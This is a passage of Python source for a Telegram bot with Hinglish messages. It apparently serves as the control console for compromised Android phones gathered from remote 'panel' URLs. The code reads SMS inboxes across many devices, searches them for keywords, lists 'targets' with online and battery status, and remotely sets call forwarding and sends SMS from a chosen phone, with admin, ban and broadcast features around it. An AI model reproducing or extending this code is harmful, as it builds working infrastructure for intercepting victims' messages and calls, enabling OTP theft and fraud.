            kb = InlineKeyboardMarkup([[InlineKeyboardButton("← BACK", callback_data="admin_refresh")]])
            await safe_edit(query, text, reply_markup=kb)
            return
        rows = []
        lines = [f"🚫 <b>Banned Users ({len(banned)})</b>", "━━━━━━━━━━━━━━━━━━"]
        for uid, udata in banned[:20]:
            name = udata.get("name", "Unknown")
            lines.append(f"• {name} — <code>{uid}</code>")
            rows.append([InlineKeyboardButton(f"🔓 Unban: {name[:20]} ({uid})", callback_data=f"unban:{uid}")])
        rows.append([InlineKeyboardButton("← BACK", callback_data="admin_refresh")])
        await safe_edit(query, "\n".join(lines), reply_markup=InlineKeyboardMarkup(rows))
        return

    # ── BULK REVOKE ──────────────────────────────────────
    if data == "admin_bulk_revoke" and staff:
        sel = bulk_revoke_sel.setdefault(chat_id, set())
        rows = []
        lines = [
            "🔁 <b>Bulk Revoke</b>",
            "━━━━━━━━━━━━━━━━━━",
            f"Selected: <b>{len(sel)}</b>\n",
            "User select karo toggle ke liye:"
        ]
        for uid in list(allowed_users)[:30]:
            udata = all_users.get(uid, {})
            name  = udata.get("name", "Unknown")
            tick  = "✅" if uid in sel else "⬜"
            rows.append([InlineKeyboardButton(
                f"{tick} {name[:22]} ({uid})",
                callback_data=f"brtoggle:{uid}"
            )])
        rows.append([
            InlineKeyboardButton(f"🔁 REVOKE {len(sel)} USERS", callback_data="brexec"),
            InlineKeyboardButton("✕ CANCEL", callback_data="brcancel"),
        ])
        await safe_edit(query, "\n".join(lines), reply_markup=InlineKeyboardMarkup(rows))
        return

    if data.startswith("brtoggle:") and staff:
        try:
            uid = int(data[9:])
        except ValueError:
            await query.answer(); return
        sel = bulk_revoke_sel.setdefault(chat_id, set())
        if uid in sel: sel.discard(uid)
        else:          sel.add(uid)
        await query.answer(f"{'✅ Selected' if uid in sel else '⬜ Deselected'}")
        # Re-render
        rows = []
        lines = [
            "🔁 <b>Bulk Revoke</b>", "━━━━━━━━━━━━━━━━━━",
            f"Selected: <b>{len(sel)}</b>\n", "User select karo:"
        ]
        for auid in list(allowed_users)[:30]:
            udata = all_users.get(auid, {})
            name  = udata.get("name", "Unknown")
            tick  = "✅" if auid in sel else "⬜"
            rows.append([InlineKeyboardButton(
                f"{tick} {name[:22]} ({auid})",
                callback_data=f"brtoggle:{auid}"
            )])
        rows.append([
            InlineKeyboardButton(f"🔁 REVOKE {len(sel)} USERS", callback_data="brexec"),
            InlineKeyboardButton("✕ CANCEL", callback_data="brcancel"),
        ])
        await safe_edit(query, "\n".join(lines), reply_markup=InlineKeyboardMarkup(rows))
        return

    if data == "brexec" and staff:
        sel = bulk_revoke_sel.pop(chat_id, set())
        if not sel:
            await query.answer("Koi user select nahi tha.", show_alert=True)
            await safe_edit(query, admin_panel_text(chat_id), reply_markup=admin_keyboard(chat_id))
            return
        for uid in sel:
            revoke_access(uid)
        await query.answer(f"✅ {len(sel)} users ka access revoked!", show_alert=True)
        await log_event("REVOKE", f"🔁 Bulk revoke: {len(sel)} users\n🛡 Admin: <code>{chat_id}</code>")
        await safe_edit(query, admin_panel_text(chat_id), reply_markup=admin_keyboard(chat_id))
        return

    if data == "brcancel" and staff:
        bulk_revoke_sel.pop(chat_id, None)
        await safe_edit(query, admin_panel_text(chat_id), reply_markup=admin_keyboard(chat_id))
        return

# ═══════════════════════════════════════════════════════
#  FULL KEYWORD SEARCH HELPER
# ═══════════════════════════════════════════════════════

async def _run_full_keyword_search(chat_id: int, keyword: str, is_admin: bool, send_to: int, ctx) -> None:
    import io
    esc_kw   = html_escape(keyword)
    wait_msg = await ctx.bot.send_message(
        send_to,
        f"🔎 Poora search chal raha hai — keyword <code>{esc_kw}</code>...\n⏳ Wait karein...",
        parse_mode="HTML"
    )

    devices = await get_all_devices(is_admin)
    devices_with_nums = [d for d in devices if d.numbers]

    kw_sem = asyncio.Semaphore(30)
    async def _fetch(d):
        async with kw_sem:
            return await get_device_sms(d, limit=SMS_LIMIT)

    sms_results = await asyncio.gather(*(_fetch(d) for d in devices_with_nums), return_exceptions=True)

    no_keyword_numbers = []
    no_sms_skipped     = 0
    keyword_matched    = 0

    for d, smss in zip(devices_with_nums, sms_results):
        if isinstance(smss, Exception) or not smss:
            no_sms_skipped += 1
            continue
        keyword_found = False
        for sms in smss:
            body = (sms.get("body") or sms.get("message") or sms.get("text") or "").lower()
            if keyword in body:
                keyword_found = True
                break
        if keyword_found:
            keyword_matched += 1
        else:
            latest_sms   = smss[0]
            body_preview = (latest_sms.get("body") or latest_sms.get("message") or latest_sms.get("text") or "")[:80]
            no_keyword_numbers.append((d, latest_sms, body_preview))

    try: await wait_msg.delete()
    except: pass

    total_checked = len(devices_with_nums)
    found_count   = len(no_keyword_numbers)

    if not no_keyword_numbers:
        await ctx.bot.send_message(
            send_to,
            f"🔎 <b>Keyword Search: <code>{esc_kw}</code></b>\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"📱 Checked: {total_checked}  |  ✅ Keyword mila (skip): {keyword_matched}  |  ⏭ No SMS: {no_sms_skipped}\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"✅ Sabhi numbers mein keyword mila — koi result nahi.",
            parse_mode="HTML"
        )
        return

    header = (
        f"🔎 <b>Keyword Search: <code>{esc_kw}</code></b>\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"📱 Checked: {total_checked}  |  ✅ Skip (matched): {keyword_matched}  |  ⏭ No SMS: {no_sms_skipped}\n"
        f"🎯 Keyword NAHI mila: <b>{found_count}</b> numbers\n"
        f"━━━━━━━━━━━━━━━━━━\n"
    )
    lines = []
    rows  = []
    for i, (d, latest_sms, preview) in enumerate(no_keyword_numbers[:30], 1):
        icon    = "🟢" if d.status == "online" else "🔴"
        num_str = d.numbers[0] if d.numbers else d.name
        dt      = sms_date(latest_sms)
        lines.append(f"{i}. {icon} {html_escape(num_str)}  [{html_escape(d.db_tag)}]  📅 {dt}\n    💬 {html_escape(preview)}...")
        if i <= 15:
            rows.append([InlineKeyboardButton(f"{icon} {num_str}", callback_data=f"sel:{d.id}")])

    full_text = header + "\n".join(lines)
    if len(full_text) > 4000:
        full_text = full_text[:3990] + "\n..."
    rows.append([InlineKeyboardButton("✕ CLOSE", callback_data="close_msg")])
    await ctx.bot.send_message(send_to, full_text, reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")

    all_nums = [d.numbers[0] if d.numbers else d.name for d, _, __ in no_keyword_numbers]
    file_content = (
        f"Keyword Search: {keyword}\n"
        f"Checked: {total_checked} | Mila+Skip: {keyword_matched} | No SMS: {no_sms_skipped}\n"
        f"Keyword NAHI mila: {found_count} numbers\n"
        f"{'='*40}\n"
        + "\n".join(all_nums)
    ).encode("utf-8")
    file_obj      = io.BytesIO(file_content)
    file_obj.name = f"keyword_{keyword[:20]}.txt"
    await ctx.bot.send_document(
        send_to,
        document=file_obj,
        filename=file_obj.name,
        caption=f"📄 <code>{esc_kw}</code> — {found_count} numbers (keyword nahi mila)",
        parse_mode="HTML"
    )

# ═══════════════════════════════════════════════════════
#  DOCUMENT HANDLER
# ═══════════════════════════════════════════════════════

async def on_document(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    is_admin = (chat_id in ADMIN_IDS)

    # ── WELCOME MEDIA INTERCEPT (document as welcome media) ──
    if is_admin and chat_id in pending_setwelcome:
        await on_media(update, ctx)
        return

    if not has_access(chat_id):
        await update.message.reply_text(NO_ACCESS_TEXT, parse_mode="HTML"); return
    if all_users.get(chat_id, {}).get("banned"): return

    # ── MAINTENANCE GATE ──────────────────────────────────
    if is_under_maintenance(chat_id):
        await update.message.reply_text(q(f"🔧 <b>Maintenance Mode</b>\n\n{MAINTENANCE_MSG}"), parse_mode="HTML")
        return

    doc = update.message.document
    if not doc: return

    fname = doc.file_name or ""
    mime  = doc.mime_type or ""

    # ── IMPORT HANDLER ────────────────────────────────────
    if is_admin and chat_id in pending_import_format:
        fmt = pending_import_format.pop(chat_id)
        wait_msg = await update.message.reply_text(q("⏳ File import ho rahi hai..."), parse_mode="HTML")

        if doc.file_size and doc.file_size > 10_000_000:
            await wait_msg.edit_text(q("❌ File bahut badi hai (max 10MB)."), parse_mode="HTML")
            return

        try:
            tg_file = await ctx.bot.get_file(doc.file_id)
            buf = io.BytesIO()
            await tg_file.download_to_memory(buf)
            raw = buf.getvalue()
        except Exception as e:
            await wait_msg.edit_text(q(f"❌ File download error: {e}"), parse_mode="HTML")
            return

        users_added = dbs_added = allowed_added = 0
        err = ""

        if fmt == "json":
            users_added, dbs_added, allowed_added, err = _import_from_json_bytes(raw)
        elif fmt == "sqlite":
            users_added, dbs_added, allowed_added, err = _import_from_sqlite_bytes(raw)
        elif fmt == "csv_users":
            users_added, dbs_added, allowed_added, err = _import_from_csv_bytes(raw, "users")
        elif fmt == "csv_dbs":
            users_added, dbs_added, allowed_added, err = _import_from_csv_bytes(raw, "databases")

        if err:
            await wait_msg.edit_text(q(f"❌ Import failed:\n{err}"), parse_mode="HTML")
        else:
            await wait_msg.edit_text(
                q(
                    f"✅ <b>Import Complete!</b>\n"
                    f"━━━━━━━━━━━━━━━━━━\n"
                    f"👥 Users added: <b>{users_added}</b>\n"
                    f"📡 Databases added: <b>{dbs_added}</b>\n"
                    f"🔓 Allowed users added: <b>{allowed_added}</b>\n"
                    f"━━━━━━━━━━━━━━━━━━\n"
                    f"Duplicates automatically skipped."
                ),
                parse_mode="HTML"
            )
            await log_event("DB_ADD", f"📥 Import ({fmt})\n"
                                       f"Users: +{users_added} | DBs: +{dbs_added}\n"
                                       f"By admin: <code>{chat_id}</code>")
        return

    if not (fname.endswith(".txt") or "text" in mime):
        await update.message.reply_text("⚠️ Sirf .txt file bhejein jisme numbers hon (ek per line).")
        return

    if doc.file_size and doc.file_size > 500_000:
        await update.message.reply_text("⚠️ File bahut badi hai (max 500KB).")
        return

    wait_msg = await update.message.reply_text("📂 File padh raha hoon...")
    try:
        tg_file = await ctx.bot.get_file(doc.file_id)
        import io as _io
        buf = _io.BytesIO()
        await tg_file.download_to_memory(buf)
        content = buf.getvalue().decode("utf-8", errors="ignore")
    except Exception as e:
        await wait_msg.edit_text(f"❌ File download error: {e}")
        return

    raw_queries = re.split(r"[\n,;\s]+", content.strip())
    queries = [re.sub(r"\D", "", q) for q in raw_queries if len(re.sub(r"\D", "", q)) >= 8]
    queries = list(dict.fromkeys(queries))

    if not queries:
        await wait_msg.edit_text("❌ File mein koi valid number nahi mila (min 8 digits chahiye).")
        return

    await wait_msg.edit_text(
        f"📂 File mein <b>{len(queries)}</b> numbers mile.\n🔍 Search ho raha hai...",
        parse_mode="HTML"
    )

    devices = await get_all_devices(is_admin)

    device_num_index = {}
    for d in devices:
        for num in d.numbers:
            clean = re.sub(r"\D", "", num)
            if clean not in device_num_index:
                device_num_index[clean] = []
            device_num_index[clean].append(d)

    results_found   = []
    results_missing = []
    for q in queries:
        matched = []
        for stored_num, devs in device_num_index.items():
            if q in stored_num or stored_num in q:
                for d in devs:
                    if d not in matched:
                        matched.append(d)
        if matched: results_found.append((q, matched))
        else:       results_missing.append(q)

    try: await wait_msg.delete()
    except: pass

    found_c = len(results_found)
    miss_c  = len(results_missing)

    summary = (
        f"🎯 <b>File Bulk Search Results</b>\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"📋 File mein numbers : <b>{len(queries)}</b>\n"
        f"✅ Mila              : <b>{found_c}</b>\n"
        f"❌ Nahi Mila         : <b>{miss_c}</b>\n"
        f"━━━━━━━━━━━━━━━━━━"
    )
    rows = []
    for q, devs in results_found[:20]:
        d = devs[0]
        icon = "🟢" if d.status == "online" else "🔴"
        num_label = d.numbers[0] if d.numbers else d.name
        rows.append([InlineKeyboardButton(f"{icon} {q} → [{d.db_tag}] {num_label}", callback_data=f"sel:{d.id}")])
    rows.append([InlineKeyboardButton("✕ CLOSE", callback_data="close_msg")])
    await update.message.reply_text(summary, reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")

    import io
    file_lines = [
        f"=== FILE BULK SEARCH RESULTS ===",
        f"Source file: {fname}",
        f"Total: {len(queries)} | Mila: {found_c} | Nahi Mila: {miss_c}",
        f"{'='*40}", "",
        "✅ MILA (Found):",
    ]
    for q, devs in results_found:
        d = devs[0]
        status = "ONLINE" if d.status == "online" else "offline"
        num_label = d.numbers[0] if d.numbers else d.name
        file_lines.append(f"  {q}  →  [{d.db_tag}] {num_label}  ({status})")
    file_lines += ["", "❌ NAHI MILA (Not Found):"]
    for q in results_missing:
        file_lines.append(f"  {q}")

    file_bytes = "\n".join(file_lines).encode("utf-8")
    file_obj   = io.BytesIO(file_bytes)
    file_obj.name = "bulk_result.txt"
    await update.message.reply_document(
        document=file_obj,
        filename="bulk_result.txt",
        caption=f"📄 Full result — {found_c} mila, {miss_c} nahi mila",
    )

# ═══════════════════════════════════════════════════════
#  TEXT HANDLER & INPUT PIPELINES
# ═══════════════════════════════════════════════════════

async def on_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    global DATABASES
    chat_id = update.effective_chat.id
    text = (update.message.text or "").strip()
    is_admin = is_super(chat_id)
    staff = is_mod(chat_id)
    compact = get_prefs(chat_id).get("compact", False)

    if all_users.get(chat_id, {}).get("banned") or is_spamming(chat_id): return

    # ── MAINTENANCE GATE ────────────────────────────────
    if is_under_maintenance(chat_id):
        await update.message.reply_text(q(f"🔧 <b>Maintenance Mode</b>\n\n{MAINTENANCE_MSG}"), parse_mode="HTML")
        return

    # ── CANCEL PENDING SETWELCOME ────────────────────────
    if text.lower() in ("/cancel", "cancel") and chat_id in pending_setwelcome:
        pending_setwelcome.pop(chat_id, None)
        await update.message.reply_text(q("❌ Welcome media set cancelled."), parse_mode="HTML")
        return

    if chat_id in pending_action:
        act_data = pending_action.pop(chat_id)
        action = act_data["action"]

        if action == "search_num_pipe":
            if not has_access(chat_id):
                await update.message.reply_text(NO_ACCESS_TEXT, parse_mode="HTML"); return
            devices = await get_all_devices(is_admin)
            clean_q = re.sub(r"\D", "", text)
            found = [
                d for d in devices
                if any(clean_q in re.sub(r"\D", "", num) for num in d.numbers)
                and (is_admin or d.db_tag not in ADMIN_ONLY_TAGS)
            ]
            if found:
                rows = [[InlineKeyboardButton(
                    f"📱 [{fd.db_tag}] {fd.numbers[0] if fd.numbers else fd.name}",
                    callback_data=f"sel:{fd.id}"
                )] for fd in found[:15]]
                await update.message.reply_text("🎯 Matched Targets:", reply_markup=InlineKeyboardMarkup(rows))
            else:
                await update.message.reply_text("❌ Yeh number kisi bhi database mein nahi mila.")
            return

        if action == "bulk_search_pipe":
            if not has_access(chat_id):
                await update.message.reply_text(NO_ACCESS_TEXT, parse_mode="HTML"); return
            raw_queries = re.split(r"[\n,;\s]+", text.strip())
            queries = [re.sub(r"\D", "", q) for q in raw_queries if len(re.sub(r"\D", "", q)) >= 8]
            queries = list(dict.fromkeys(queries))

            if not queries:
                await update.message.reply_text("❌ Koi valid number nahi mila (min 8 digits chahiye).")
                return

            devices = await get_all_devices(is_admin)
            device_num_index = {}
            for d in devices:
                for num in d.numbers:
                    clean = re.sub(r"\D", "", num)
                    if clean not in device_num_index:
                        device_num_index[clean] = []
                    device_num_index[clean].append(d)

            wait_msg = await update.message.reply_text(
                f"🔍 <b>{len(queries)}</b> numbers search ho rahe hain...\n⏳ Wait karein...",
                parse_mode="HTML"
            )

            results_found   = []
            results_missing = []

            for q in queries:
                matched = []
                for stored_num, devs in device_num_index.items():
                    if q in stored_num or stored_num in q:
                        for d in devs:
                            if d not in matched:
                                matched.append(d)
                if matched:
                    results_found.append((q, matched))
                else:
                    results_missing.append(q)

            try: await wait_msg.delete()
            except: pass

            total   = len(queries)
            found_c = len(results_found)
            miss_c  = len(results_missing)

            summary = (
                f"🎯 <b>Bulk Search Results</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"📋 Total searched : <b>{total}</b>\n"
                f"✅ Mila           : <b>{found_c}</b>\n"
                f"❌ Nahi Mila      : <b>{miss_c}</b>\n"
                f"━━━━━━━━━━━━━━━━━━"
            )

            rows = []
            for q, devs in results_found[:20]:
                d = devs[0]
                icon = "🟢" if d.status == "online" else "🔴"
                num_label = d.numbers[0] if d.numbers else d.name
                rows.append([InlineKeyboardButton(
                    f"{icon} {q} → [{d.db_tag}] {num_label}",
                    callback_data=f"sel:{d.id}"
                )])
            rows.append([InlineKeyboardButton("✕ CLOSE", callback_data="close_msg")])
            await update.message.reply_text(summary, reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")

            import io
            file_lines = [
                f"=== BULK SEARCH RESULTS ===",
                f"Total: {total} | Mila: {found_c} | Nahi Mila: {miss_c}",
                f"{'='*40}",
                "",
                "✅ MILA (Found):",
            ]
            for q, devs in results_found:
                d = devs[0]
                status = "ONLINE" if d.status == "online" else "offline"
                num_label = d.numbers[0] if d.numbers else d.name
                file_lines.append(f"  {q}  →  [{d.db_tag}] {num_label}  ({status})")

            file_lines += ["", "❌ NAHI MILA (Not Found):"]
            for q in results_missing:
                file_lines.append(f"  {q}")

            file_bytes = "\n".join(file_lines).encode("utf-8")
            file_obj   = io.BytesIO(file_bytes)
            file_obj.name = "bulk_search_result.txt"
            await update.message.reply_document(
                document=file_obj,
                filename="bulk_search_result.txt",
                caption=f"📄 Full result — {found_c} mila, {miss_c} nahi mila",
            )
            return

        if action == "keyword_search_pipe":
            if not has_access(chat_id):
                await update.message.reply_text(NO_ACCESS_TEXT, parse_mode="HTML"); return
            keyword = text.strip().lower()
            if not keyword:
                await update.message.reply_text("❌ Keyword empty hai. Dobara bhejein.")
                return

            esc_kw   = html_escape(keyword)
            wait_msg = await update.message.reply_text(
                f"🔎 Keyword <code>{esc_kw}</code> ka sample dhundh raha hoon...\n⏳ Ek second...",
                parse_mode="HTML"
            )

            devices = await get_all_devices(is_admin)
            devices_with_nums = [d for d in devices if d.numbers]
            preview_devices   = devices_with_nums[:20]

            kw_sem = asyncio.Semaphore(10)
            async def fetch_sms_safe(d):
                async with kw_sem:
                    return await get_device_sms(d, limit=SMS_LIMIT)

            preview_results = await asyncio.gather(
                *(fetch_sms_safe(d) for d in preview_devices), return_exceptions=True
            )

            sample_sms  = None
            sample_dev  = None
            sample_body = ""
            for d, smss in zip(preview_devices, preview_results):
                if isinstance(smss, Exception) or not smss: continue
                for sms in smss:
                    body = (sms.get("body") or sms.get("message") or sms.get("text") or "")
                    if keyword in body.lower():
                        sample_sms  = sms
                        sample_dev  = d
                        sample_body = body
                        break
                if sample_sms: break

            try: await wait_msg.delete()
            except: pass

            if not sample_sms:
                preview_text = (
                    f"🔎 <b>Keyword Preview: <code>{esc_kw}</code></b>\n"
                    f"━━━━━━━━━━━━━━━━━━\n"
                    f"⚠️ Pehle 20 devices mein yeh keyword kisi SMS mein nahi mila.\n\n"
                    f"Phir bhi <b>poora search</b> chalana chahte hain?\n"
                    f"━━━━━━━━━━━━━━━━━━"
                )
            else:
                num_lbl    = sample_dev.numbers[0] if sample_dev.numbers else sample_dev.name
                sender     = sample_sms.get("sender", "Unknown")
                dt         = sms_date(sample_sms)
                highlighted = sample_body.replace(keyword, f"【{keyword}】")[:300]
                preview_text = (
                    f"🔎 <b>Keyword Preview: <code>{esc_kw}</code></b>\n"
                    f"━━━━━━━━━━━━━━━━━━\n"
                    f"📱 Number : {html_escape(num_lbl)}\n"
                    f"👤 From   : {html_escape(sender)}\n"
                    f"📅 Date   : {dt}\n"
                    f"━━━━━━━━━━━━━━━━━━\n"
                    f"💬 <b>Message:</b>\n{html_escape(highlighted)}{'...' if len(sample_body) > 300 else ''}\n"
                    f"━━━━━━━━━━━━━━━━━━\n"
                    f"✅ Kya yeh sahi match hai? Confirm karo tab poora search chalega."
                )

            pending_kw_confirm[chat_id] = keyword

            confirm_kb = InlineKeyboardMarkup([
                [
                    InlineKeyboardButton("✅ Haan, Poora Search Karo", callback_data=f"kw_confirm:{chat_id}"),
                    InlineKeyboardButton("❌ Cancel", callback_data=f"kw_cancel:{chat_id}"),
                ]
            ])
            await update.message.reply_text(preview_text, reply_markup=confirm_kb, parse_mode="HTML")
            return

        if action == "wm_edit_caption":
            if not is_admin:
                await update.message.reply_text(NO_ACCESS_TEXT, parse_mode="HTML"); return
            WELCOME_MEDIA["caption"] = text
            save_data()
            await update.message.reply_text(
                q(
                    "✅ <b>Default Caption Updated!</b>\n\n"
                    f"Preview:\n{text[:400]}"
                ),
                parse_mode="HTML"
            )
            return

        if action == "wm_user_add_id":
            if not is_admin:
                await update.message.reply_text(NO_ACCESS_TEXT, parse_mode="HTML"); return
            try:
                target_uid = int(text.strip())
            except ValueError:
                await update.message.reply_text(q("❌ Valid user ID (number) daalein."), parse_mode="HTML")
                return
            # Init blank override if not exists
            if target_uid not in USER_WELCOME_MEDIA:
                USER_WELCOME_MEDIA[target_uid] = {
                    "enabled": True, "type": None, "file_id": None,
                    "caption": WELCOME_MEDIA.get("caption", ""),
                }
                save_data()
            pending_setwelcome[chat_id] = target_uid
            udata = all_users.get(target_uid, {})
            name  = udata.get("name", f"User {target_uid}")
            await update.message.reply_text(
                q(
                    f"👤 <b>{name} ({target_uid})</b>\n"
                    f"━━━━━━━━━━━━━━━━━━\n"
                    f"Ab media bhejein (photo / video / GIF / sticker / audio / doc).\n"
                    f"<i>/cancel to cancel.</i>"
                ),
                parse_mode="HTML"
            )
            return

        if action == "wm_user_edit_caption":
            if not is_admin:
                await update.message.reply_text(NO_ACCESS_TEXT, parse_mode="HTML"); return
            target_uid = act_data.get("target_uid")
            if not target_uid:
                return
            if target_uid not in USER_WELCOME_MEDIA:
                USER_WELCOME_MEDIA[target_uid] = {
                    "enabled": True, "type": None, "file_id": None, "caption": "",
                }
            # Empty text → revert to default caption
            USER_WELCOME_MEDIA[target_uid]["caption"] = text if text.strip() else WELCOME_MEDIA.get("caption", "")
            save_data()
            await update.message.reply_text(
                q(f"✅ <b>Caption updated for user {target_uid}!</b>"),
                parse_mode="HTML"
            )
            return

        if action == "set_device_nick" and is_admin:
            dev_id = act_data["dev_id"]
            nick   = text.strip()
            if nick:
                device_nicknames[dev_id] = nick[:30]
                await update.message.reply_text(
                    q(f"🏷 Nickname set: <b>{html_escape(nick[:30])}</b>\nDevice: <code>{dev_id[:12]}</code>"),
                    parse_mode="HTML"
                )
            else:
                device_nicknames.pop(dev_id, None)
                await update.message.reply_text(q("🏷 Nickname deleted."), parse_mode="HTML")
            save_data()
            return

        if action == "execute_cf":
            dev_id = act_data["dev_id"]
            devices = await get_all_devices(is_admin)
            device = next((d for d in devices if d.id == dev_id), None)
            if not device: return
            ok = await write_call_forward(device, text)
            await update.message.reply_text("✅ Call forward pushed!" if ok else "❌ Command failed.")
            return

        if action == "execute_ss":
            dev_id = act_data["dev_id"]
            devices = await get_all_devices(is_admin)
            device = next((d for d in devices if d.id == dev_id), None)
            if not device: return
            try:
                to_n, body_m = text.split(":", 1)
                ok = await write_send_sms(device, to_n.strip(), body_m.strip())
                await update.message.reply_text("✅ SMS sent!" if ok else "❌ Failed.")
            except:
                await update.message.reply_text("❌ Invalid format. Use: TARGET_NUMBER:MESSAGE")
            return

        if action == "add_bulk_db" and is_admin:
            success_count = invalid_count = duplicate_count = 0
            existing_urls = [url.strip().lower() for url in DATABASES.values()]
            newly_added = {}
            for line in text.split("\n"):
                line = line.strip()
                if not line or "=" not in line: invalid_count += 1; continue
                tag, url = line.split("=", 1)
                tag = tag.strip(); url = url.strip()
                if not (url.startswith("http://") or url.startswith("https://")):
                    invalid_count += 1; continue
                if url.lower() in existing_urls:
                    duplicate_count += 1; continue
                DATABASES[tag] = url; existing_urls.append(url.lower()); success_count += 1
                newly_added[tag] = url
            save_data()

            await update.message.reply_text(
                q(
                    f"✅ Panel URLs Added!\n"
                    f"✅ Added: {success_count}\n"
                    f"🔁 Duplicates: {duplicate_count}\n"
                    f"❌ Invalid: {invalid_count}\n\n"
                    f"🔄 Naye panels ka data fetch ho raha hai..."
                ),
                parse_mode="HTML"
            )
            if newly_added:
                for tag_added in newly_added:
                    await log_event("DB_ADD",
                        f"📡 Tag: <code>{tag_added}</code>\n"
                        f"🛡 By admin: <code>{chat_id}</code>"
                    )

            if newly_added:
                fetch_tasks = {tag: fetch_db_data(tag, url) for tag, url in newly_added.items()}
                results = await asyncio.gather(*fetch_tasks.values())
                for tag, devices in zip(fetch_tasks.keys(), results):
                    GLOBAL_DEVICE_CACHE[tag] = devices

                for tag, devices in zip(fetch_tasks.keys(), results):
                    if not devices:
                        await update.message.reply_text(
                            f"📡 <b>{tag}</b>\n📭 Koi device nahi mila is panel mein.",
                            parse_mode="HTML"
                        )
                        continue

                    online = sum(1 for d in devices if d.status == "online")
                    num_lines = [f"📡 <b>{tag}</b> — {len(devices)} devices, {online} online\n━━━━━━━━━━━━━━━━━━"]
                    num_count = 0
                    for i, d in enumerate(sorted(devices, key=lambda x: (0 if x.status == "online" else 1)), 1):
                        icon = "🟢" if d.status == "online" else "🔴"
                        batt = f" 🔋{d.battery}%" if d.battery else ""
                        if d.numbers:
                            nums_str = " | ".join(d.numbers)
                            num_lines.append(f"{i}. {icon} {nums_str}{batt}")
                            num_count += len(d.numbers)
                        else:
                            num_lines.append(f"{i}. {icon} ⚙️ {d.name[:20]}{batt}")
                    num_lines.append(f"━━━━━━━━━━━━━━━━━━\n📲 Total Numbers: {num_count}")

                    msg_text = "\n".join(num_lines)
                    if len(msg_text) > 4000:
                        await update.message.reply_text(msg_text[:4000], parse_mode="HTML")
                    else:
                        await update.message.reply_text(msg_text, parse_mode="HTML")
            return

        if action == "grant_access_pipe" and staff:
            try:
                target_id = int(text.strip())
                grant_access(target_id)
                udata = all_users.get(target_id, {})
                name = udata.get("name", "Unknown")
                await update.message.reply_text(q(f"✅ Access granted to {name} ({target_id})"), parse_mode="HTML")
                await log_event("GRANT",
                    f"🆔 User: <code>{target_id}</code>\n"
                    f"👤 Name: {name}\n"
                    f"🛡 By admin: <code>{chat_id}</code>"
                )
                try:
                    await ctx.bot.send_message(
                        target_id,
                        q("✅ <b>Access Granted!</b>\n\nAapko bot use karne ki ijazat mil gayi.\n/start karein."),
                        parse_mode="HTML"
                    )
                except: pass
            except ValueError:
                await update.message.reply_text(q("❌ Sahi user ID daalein (sirf number)."), parse_mode="HTML")
            return

        if action == "revoke_access_pipe" and staff:
            try:
                target_id = int(text.strip())
                revoke_access(target_id)
                await update.message.reply_text(q(f"❌ Access revoked for user {target_id}"), parse_mode="HTML")
                await log_event("REVOKE",
                    f"🆔 User: <code>{target_id}</code>\n"
                    f"🛡 By admin: <code>{chat_id}</code>"
                )
            except ValueError:
                await update.message.reply_text(q("❌ Sahi user ID daalein (sirf number)."), parse_mode="HTML")
            return

        if action == "ban_user_pipe" and staff:
            try:
                target_id = int(text.strip())
                if target_id in ADMIN_IDS:
                    await update.message.reply_text(q("🚫 Admin ko ban nahi kar sakte."), parse_mode="HTML")
                    return
                if target_id not in all_users:
                    all_users[target_id] = {
                        "name": "Unknown", "username": "",
                        "joined_at": datetime.now().strftime("%d %b %Y %I:%M %p"),
                        "banned": True,
                    }
                else:
                    all_users[target_id]["banned"] = True
                revoke_access(target_id)
                save_data()
                name = all_users[target_id].get("name", str(target_id))
                await update.message.reply_text(
                    q(f"🚫 <b>Banned</b>: {html_escape(name)} (<code>{target_id}</code>)"),
                    parse_mode="HTML"
                )
                await log_event("BAN",
                    f"🚫 Banned\n🆔 <code>{target_id}</code>\n👤 {html_escape(name)}\n🛡 Admin: <code>{chat_id}</code>"
                )
                try:
                    await ctx.bot.send_message(
                        target_id,
                        q("🚫 Aapko is bot se ban kar diya gaya hai."),
                        parse_mode="HTML"
                    )
                except Exception:
                    pass
            except ValueError:
                await update.message.reply_text(q("❌ Sahi user ID daalein (sirf number)."), parse_mode="HTML")
            return

        if action == "add_mod_pipe" and is_admin:
            try:
                target_id = int(text.strip())
                if target_id in ADMIN_IDS:
                    await update.message.reply_text(q("ℹ️ Yeh user already SUPER admin hai."), parse_mode="HTML")
                    return
                MOD_IDS.add(target_id)
                grant_access(target_id)  # mod must have access
                save_data()
                udata = all_users.get(target_id, {})
                name = udata.get("name", str(target_id))
                await update.message.reply_text(
                    q(f"🛡 <b>Mod added</b>: {html_escape(name)} (<code>{target_id}</code>)\n"
                      f"Grant / revoke / ban allowed. Config locked."),
                    parse_mode="HTML",
                )
                await log_event("ADMIN", f"🛡 Mod added\n🆔 <code>{target_id}</code>\nBy: <code>{chat_id}</code>")
                try:
                    await ctx.bot.send_message(
                        target_id,
                        q("🛡 Aapko <b>MOD</b> role mil gaya.\n/start → Admin panel (limited)."),
                        parse_mode="HTML",
                    )
                except Exception:
                    pass
            except ValueError:
                await update.message.reply_text(q("❌ Sahi user ID daalein (sirf number)."), parse_mode="HTML")
            return

        if action == "broadcast_msg" and is_admin:
            src_chat_id = update.effective_chat.id
            src_msg_id  = update.message.message_id
            success = blocked = pin_ok = pin_fail = 0

            status_msg = await update.message.reply_text(
                q("📢 <b>Broadcast shuru ho raha hai...</b>\n⏳ Wait karein..."),
                parse_mode="HTML"
            )

            for uid in list(all_users.keys()):
                uid = int(uid)
                try:
                    sent = await ctx.bot.copy_message(
                        chat_id=uid,
                        from_chat_id=src_chat_id,
                        message_id=src_msg_id,
                    )
                    success += 1
                    # Pin the sent message
                    try:
                        await ctx.bot.pin_chat_message(
                            chat_id=uid,
                            message_id=sent.message_id,
                            disable_notification=True,
                        )
                        pin_ok += 1
                    except Exception:
                        pin_fail += 1
                    await asyncio.sleep(0.05)
                except (Forbidden, TelegramError):
                    blocked += 1
                except Exception:
                    pass

            try:
                await status_msg.edit_text(
                    q(
                        f"✅ <b>Broadcast Complete!</b>\n"
